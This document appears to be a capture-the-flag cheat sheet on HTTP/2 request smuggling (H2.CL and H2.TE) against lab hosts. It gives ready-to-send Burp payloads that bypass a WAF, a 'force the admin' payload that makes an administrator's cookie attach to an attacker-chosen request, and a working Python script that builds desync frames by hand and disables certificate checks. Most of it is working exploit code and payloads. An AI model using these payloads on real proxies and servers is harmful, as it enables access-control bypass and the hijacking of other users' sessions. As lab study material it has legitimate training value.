# H2.CL and H2.TE

Carry a smuggled HTTP/1.1 request in the DATA frame of a normal-looking H2 `POST`. If the proxy trusts the attacker `content-length` (H2.CL) or forwards `transfer-encoding` (H2.TE) on rewrite, the back-end parses the smuggled bytes as a separate request.

**H2.CL** - WAF bypass / reveal flag (Burp form; uncheck Update Content-Length, send as HTTP/2, set CL `0` by hand):

```http
POST /index.php HTTP/2
Host: http2.htb
Content-Length: 0

POST /index.php?reveal_flag=1 HTTP/1.1
Host: http2.htb
```

**H2.TE** - same, with `Transfer-Encoding: chunked` and a `0\r\n\r\n` prefix before the smuggled request.

**Force the admin** - dangling dummy header absorbs the admin's request line so their cookie attaches; send, wait ~10 s, check. Without the dummy header it returns `UNAUTHORIZED`:

```http
POST / HTTP/2
Host: <TARGET>
Content-Length: 0

GET /admin/index.php?reveal_flag=1 HTTP/1.1
Foo: 
```

## When Burp/curl can't desync - raw frames

Some proxies (e.g. **Armeria**) recompute `Content-Length` on downgrade, so a plain H2.CL is silently fixed; and curl won't emit a DATA frame that contradicts `content-length`. Craft frames with `hyperframe` + `hpack`:

```python
import socket, ssl
from hyperframe.frame import SettingsFrame, HeadersFrame, DataFrame
from hpack import Encoder

HOST, PORT, AUTH = "target.htb", 443, "target.htb"
ctx = ssl.create_default_context(); ctx.check_hostname=False
ctx.verify_mode=ssl.CERT_NONE; ctx.set_alpn_protocols(["h2"])
s = ctx.wrap_socket(socket.create_connection((HOST,PORT)), server_hostname=HOST)
s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"); s.sendall(SettingsFrame(0).serialize())
enc = Encoder()
h = HeadersFrame(1); h.flags = {"END_HEADERS"}            # NOT END_STREAM
h.data = enc.encode([(":method","POST"),(":path","/index.php"),
    (":authority",AUTH),(":scheme","https"),("content-length","0")])
s.sendall(h.serialize())
d = DataFrame(1); d.flags = {"END_STREAM"}
d.data = b"GET /admin/index.php?reveal_flag=1 HTTP/1.1\r\nFoo: "
s.sendall(d.serialize()); print(s.recv(65535)[:200])
```

`content-length: 0` on HEADERS, real bytes in DATA; `END_STREAM` on DATA, not HEADERS. If the proxy pins streams to separate back-end connections you won't see a response shift on your own stream - the effect still lands on the admin's connection, so use the dangling-header + wait-for-admin method. For H2.TE, swap in `transfer-encoding chunked` and make DATA `b"0\r\n\r\nGET /... HTTP/1.1\r\nFoo: "`.
